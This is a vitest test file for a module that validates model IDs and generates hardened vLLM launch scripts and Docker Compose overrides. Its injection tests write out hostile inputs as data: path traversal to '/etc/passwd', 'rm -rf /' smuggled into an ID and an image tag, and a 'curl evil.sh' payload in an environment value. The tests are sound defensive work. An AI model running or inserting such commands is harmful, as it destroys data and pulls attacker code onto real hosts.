import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import {
  VLLM_RECIPES_BASE_URL,
  validateVllmRecipeHfId,
  sanitizeVllmRecipeSlug,
  sanitizeDockerImageRef,
  buildVllmRecipeUrl,
  mapGpuInfoToVllmRecipeHardware,
  fetchVllmRecipeCatalog,
  searchVllmRecipeCatalog,
  fetchVllmRecipeTaxonomy,
  fetchVllmRecipeMetadata,
  resolveVllmRecipe,
  toVllmRecipeConfig,
  extractVllmServeArgs,
  extractVllmContainerCommandArgs,
  generateVllmRecipeLaunchScript,
  generateVllmRecipeComposeOverrideYaml,
  clearVllmRecipesCache,
} from '../vllm-recipes.js';

describe('@eluvixos/router-core vLLM Recipes (recipes.vllm.ai)', () => {
  beforeEach(() => {
    clearVllmRecipesCache();
  });

  afterEach(() => {
    vi.restoreAllMocks();
    clearVllmRecipesCache();
  });

  it('validates hfId strictly and blocks traversal / query / shell injection payloads', () => {
    expect(validateVllmRecipeHfId('  Qwen/Qwen3-32B  ')).toBe('Qwen/Qwen3-32B');
    expect(validateVllmRecipeHfId('deepseek-ai/DeepSeek-R1')).toBe('deepseek-ai/DeepSeek-R1');
    expect(validateVllmRecipeHfId('meta-llama/Llama-3.3-70B-Instruct')).toBe(
      'meta-llama/Llama-3.3-70B-Instruct'
    );

    const invalidInputs = [
      '../etc/passwd',
      'Qwen/../secret',
      'Qwen/Qwen3-32B?hardware=h100',
      'onlyone',
      'a/b/c',
      'Qwen/Qwen3;rm -rf /',
      '',
    ];
    for (const bad of invalidInputs) {
      expect(() => validateVllmRecipeHfId(bad)).toThrow();
    }

    expect(() => sanitizeVllmRecipeSlug('../bad', 'hardware')).toThrow();
    expect(sanitizeDockerImageRef('vllm/vllm-openai:v0.8.5')).toBe('vllm/vllm-openai:v0.8.5');
    expect(sanitizeDockerImageRef('vllm/vllm-openai:latest; rm -rf /')).toBe(
      'vllm/vllm-openai:latest'
    );

    const builtUrl = buildVllmRecipeUrl('Qwen/Qwen3-32B', {
      hardware: 'rtx_4090',
      variant: 'awq',
      features: ['reasoning', 'tool_calling'],
    });
    expect(builtUrl).toBe(
      `${VLLM_RECIPES_BASE_URL}/Qwen/Qwen3-32B.json?hardware=rtx_4090&variant=awq&features=reasoning%2Ctool_calling`
    );
  });

  it('maps NVIDIA, AMD, Apple, Intel, and CPU hardware profiles accurately', () => {
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'NVIDIA', model: 'NVIDIA H100 80GB HBM3', count: 8, vramTotalGb: 640 })).toMatchObject({
      hardware: 'h100',
      exactMatch: true,
    });
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'NVIDIA', model: 'NVIDIA GeForce RTX 4090', count: 1, vramTotalGb: 24 })).toMatchObject({
      hardware: 'rtx_4090',
      exactMatch: true,
    });
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'NVIDIA', model: 'NVIDIA GeForce RTX 5090', count: 2, vramTotalGb: 64 })).toMatchObject({
      hardware: 'rtx_5090_2x',
      exactMatch: true,
      suggestedTpSize: 2,
    });
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'NVIDIA', model: 'NVIDIA RTX PRO 6000 Blackwell', count: 4, vramTotalGb: 384 })).toMatchObject({
      hardware: 'rtx_pro_6000_4x',
      exactMatch: true,
      suggestedTpSize: 4,
    });
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'NVIDIA', model: 'NVIDIA L40S', count: 1, vramTotalGb: 48 })).toMatchObject({
      hardware: 'l40s',
      exactMatch: true,
    });
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'NVIDIA', model: 'NVIDIA A10G', count: 1, vramTotalGb: 24 })).toMatchObject({
      hardware: 'rtx_4090',
      exactMatch: false,
    });

    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'AMD', model: 'AMD Instinct MI300X', count: 8, vramTotalGb: 1536 })).toMatchObject({
      hardware: 'mi300x',
      exactMatch: true,
    });
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'AMD', model: 'AMD Radeon RX 7900 XTX', count: 1, vramTotalGb: 24 })).toMatchObject({
      hardware: 'mi300x',
      exactMatch: false,
      suggestedTpSize: 1,
    });

    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'APPLE', model: 'Apple M3 Max', count: 1, vramTotalGb: 64 }).hardware).toBe('apple_64gb');
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'INTEL', model: 'Intel Arc Pro B70', count: 1, vramTotalGb: 32 }).hardware).toBe('arc_pro_b70');
    expect(mapGpuInfoToVllmRecipeHardware({ vendor: 'CPU', model: 'CPU', count: 0, vramTotalGb: 0 })).toMatchObject({
      hardware: 'xeon6',
      exactMatch: false,
    });
  });

  it('fetches, caches, searches, and resolves single-node and multi-node recipes without live network calls', async () => {
    const fetchSpy = vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const url = typeof input === 'string' ? input : input.toString();
      if (url === `${VLLM_RECIPES_BASE_URL}/models.json`) {
        return new Response(
          JSON.stringify([
            { hf_id: 'Qwen/Qwen3-32B', title: 'Qwen3-32B', provider: 'Qwen', url: '/Qwen/Qwen3-32B', json: '/Qwen/Qwen3-32B.json' },
            { hf_id: 'Qwen/Qwen3-8B', title: 'Qwen3-8B', provider: 'Qwen', url: '/Qwen/Qwen3-8B', json: '/Qwen/Qwen3-8B.json' },
            { hf_id: 'deepseek-ai/DeepSeek-R1', title: 'DeepSeek-R1', provider: 'DeepSeek', url: '/deepseek-ai/DeepSeek-R1', json: '/deepseek-ai/DeepSeek-R1.json' },
          ]),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      if (url === `${VLLM_RECIPES_BASE_URL}/taxonomy.json`) {
        return new Response(
          JSON.stringify({
            hardware_profiles: {
              rtx_4090: { brand: 'NVIDIA', display_name: 'RTX 4090', gpu_count: 1, vram_gb: 24 },
              mi300x: { brand: 'AMD', display_name: 'MI300X', gpu_count: 8, vram_gb: 1536 },
            },
            model_hubs: { huggingface: { label: 'Hugging Face' } },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      if (url === `${VLLM_RECIPES_BASE_URL}/strategies.json`) {
        return new Response(
          JSON.stringify({
            single_node_tp: { name: 'single_node_tp', deploy_type: 'single_node', display_name: 'Tensor Parallel' },
            multi_node_tp: { name: 'multi_node_tp', deploy_type: 'multi_node', display_name: 'Multi-Node TP' },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      if (url === `${VLLM_RECIPES_BASE_URL}/Qwen/Qwen3-32B.json`) {
        return new Response(
          JSON.stringify({
            hf_id: 'Qwen/Qwen3-32B',
            meta: { title: 'Qwen3-32B', provider: 'Qwen', description: 'Dense model', tasks: ['text'], hardware: { h200: 'verified' } },
            model: { min_vllm_version: '0.8.5', architecture: 'dense', parameter_count: '32B', context_length: 40960 },
            variants: {
              default: { precision: 'bf16', vram_minimum_gb: 77 },
              awq: { model_id: 'Qwen/Qwen3-32B-AWQ', precision: 'int4', vram_minimum_gb: 20 },
            },
            features: {
              reasoning: { description: 'Qwen3 thinking parser', args: ['--reasoning-parser', 'qwen3'] },
              long_context: { description: 'YaRN 131k', args: ['--max-model-len', '131072'] },
            },
            opt_in_features: ['long_context'],
            recommended_command: {
              hardware: 'h200',
              strategy: 'single_node_tp',
              variant: 'default',
              command: 'vllm serve Qwen/Qwen3-32B --tensor-parallel-size 1',
              argv: ['vllm', 'serve', 'Qwen/Qwen3-32B', '--tensor-parallel-size', '1'],
              by_hardware: { h200: {}, rtx_4090: {} },
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      if (url.startsWith(`${VLLM_RECIPES_BASE_URL}/Qwen/Qwen3-32B.json?`)) {
        return new Response(
          JSON.stringify({
            hf_id: 'Qwen/Qwen3-32B',
            hardware: 'rtx_4090',
            strategy: 'single_node_tp',
            variant: 'awq',
            hub: 'huggingface',
            deploy_type: 'single_node',
            node_count: 1,
            env: { VLLM_USE_RUST_FRONTEND: '1' },
            docker_image: 'vllm/vllm-openai:latest',
            command: 'vllm serve Qwen/Qwen3-32B-AWQ --quantization awq',
            argv: ['vllm', 'serve', 'Qwen/Qwen3-32B-AWQ', '--quantization', 'awq'],
            docker_argv: ['docker', 'run', 'vllm/vllm-openai:latest', 'Qwen/Qwen3-32B-AWQ', '--quantization', 'awq'],
            selection: { hardware: 'rtx_4090', variant: 'awq', strategy: 'single_node_tp', features: ['reasoning'] },
            page_url: 'https://recipes.vllm.ai/Qwen/Qwen3-32B?hardware=rtx_4090&variant=awq',
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      if (url.startsWith(`${VLLM_RECIPES_BASE_URL}/deepseek-ai/DeepSeek-R1.json?`)) {
        return new Response(
          JSON.stringify({
            hf_id: 'deepseek-ai/DeepSeek-R1',
            hardware: 'h100',
            strategy: 'multi_node_tp',
            variant: 'default',
            deploy_type: 'multi_node',
            node_count: 2,
            env: { GLOO_SOCKET_IFNAME: '$IFACE_NAME', NCCL_SOCKET_IFNAME: '$IFACE_NAME' },
            docker_image: 'vllm/vllm-openai:latest',
            head_command: 'vllm serve deepseek-ai/DeepSeek-R1 --nnodes 2 --node-rank 0 --master-addr $HEAD_IP',
            worker_command: 'vllm serve deepseek-ai/DeepSeek-R1 --nnodes 2 --node-rank 1 --headless',
            selection: { adjusted: [{ param: 'hardware', requested: 'rtx_4090', used: 'h100', reason: 'too small' }] },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      return new Response('Not found', { status: 404 });
    });

    const catalog = await fetchVllmRecipeCatalog();
    expect(catalog).toHaveLength(3);
    // Second call uses cache
    await fetchVllmRecipeCatalog();
    expect(fetchSpy).toHaveBeenCalledTimes(1);

    const searchRes = searchVllmRecipeCatalog(catalog, 'qwen3-8b', 'Qwen');
    expect(searchRes.map((c) => c.hf_id)).toEqual(['Qwen/Qwen3-8B']);

    const taxonomy = await fetchVllmRecipeTaxonomy();
    expect(taxonomy.hardwareProfiles.rtx_4090.vram_gb).toBe(24);
    expect(taxonomy.strategies.multi_node_tp.deploy_type).toBe('multi_node');

    const meta = await fetchVllmRecipeMetadata('Qwen/Qwen3-32B');
    expect(meta.supportedHardware).toContain('rtx_4090');
    expect(meta.features.long_context.optIn).toBe(true);
    expect(meta.features.reasoning.optIn).toBe(false);

    // Default nested unwrap
    const defaultResolved = await resolveVllmRecipe('Qwen/Qwen3-32B');
    expect(defaultResolved.strategy).toBe('single_node_tp');

    // Flat query resolve
    const resolved = await resolveVllmRecipe('Qwen/Qwen3-32B', { hardware: 'rtx_4090', variant: 'awq' });
    const cfg = toVllmRecipeConfig(resolved, meta);
    expect(cfg.modelId).toBe('Qwen/Qwen3-32B-AWQ');
    expect(cfg.vramMinimumGb).toBe(20);
    expect(cfg.contextLength).toBe(40960);

    // Multi-node resolve
    const multi = await resolveVllmRecipe('deepseek-ai/DeepSeek-R1', { hardware: 'h100', strategy: 'multi_node_tp' });
    const multiCfg = toVllmRecipeConfig(multi);
    expect(multiCfg.deployType).toBe('multi_node');
    expect(multiCfg.adjusted).toHaveLength(1);
  });

  it('generates hardened launch scripts and Docker Compose overrides without injection or --privileged', () => {
    const recipe = {
      hfId: 'Qwen/Qwen3-32B',
      modelId: 'Qwen/Qwen3-32B-AWQ',
      hardware: 'rtx_4090',
      variant: 'awq',
      strategy: 'single_node_tp',
      vramMinimumGb: 20,
      dockerImage: 'vllm/vllm-openai:latest',
      env: {
        VLLM_USE_RUST_FRONTEND: '1',
        'BAD;ENV': 'ignored',
        INJECTED: 'val" && curl evil.sh #',
      },
      argv: ['vllm', 'serve', 'Qwen/Qwen3-32B-AWQ', '--quantization', 'awq', '--port', '9999'],
      dockerArgv: ['docker', 'run', 'vllm/vllm-openai:latest', 'Qwen/Qwen3-32B-AWQ', '--quantization', 'awq'],
      extraArgs: ['--max-model-len', '8192'],
    };

    const containerArgs = extractVllmContainerCommandArgs(recipe, { containerPort: 8000 });
    expect(containerArgs[0]).toBe('Qwen/Qwen3-32B-AWQ');
    expect(containerArgs).not.toContain('9999');
    expect(containerArgs).toContain('--port');
    expect(containerArgs).toContain('8000');
    expect(containerArgs).toContain('8192');

    const bareArgs = extractVllmServeArgs(recipe, { port: 8005, keepVllmServePrefix: true });
    expect(bareArgs.slice(0, 2)).toEqual(['vllm', 'serve']);
    expect(bareArgs.slice(-4)).toEqual(['--host', '127.0.0.1', '--port', '8005']);

    const script = generateVllmRecipeLaunchScript('vllm-1', 'Local vLLM', recipe, {
      port: 8005,
      gpuVendor: 'nvidia',
    });
    expect(script).toContain('--gpus all');
    expect(script).toContain('vllm_hf_cache:/root/.cache/huggingface');
    expect(script).not.toContain('--privileged');
    expect(script).not.toContain('BAD;ENV');
    expect(script).toContain(`export INJECTED='val" && curl evil.sh #'`);

    const nvidiaYaml = generateVllmRecipeComposeOverrideYaml(recipe, {
      port: 8000,
      gpuVendor: 'nvidia',
    });
    expect(nvidiaYaml).toContain('build: !reset null');
    expect(nvidiaYaml).toContain('image: "vllm/vllm-openai:latest"');
    expect(nvidiaYaml).toContain('ipc: host');
    expect(nvidiaYaml).toContain('- vllm_hf_cache:/root/.cache/huggingface');
    expect(nvidiaYaml).toContain('HF_TOKEN: "${HF_TOKEN:-}"');
    expect(nvidiaYaml).toContain('driver: nvidia');
    expect(nvidiaYaml).not.toContain('privileged: true');
    expect(nvidiaYaml).not.toContain('BAD;ENV');

    const amdYaml = generateVllmRecipeComposeOverrideYaml(
      { ...recipe, hardware: 'mi300x', dockerImage: 'vllm/vllm-openai-rocm:latest' },
      { port: 8000, gpuVendor: 'amd' }
    );
    expect(amdYaml).toContain('/dev/kfd:/dev/kfd');
    expect(amdYaml).toContain('/dev/dri:/dev/dri');
    expect(amdYaml).toContain('- seccomp:unconfined');
    expect(amdYaml).not.toContain('driver: nvidia');
  });
});
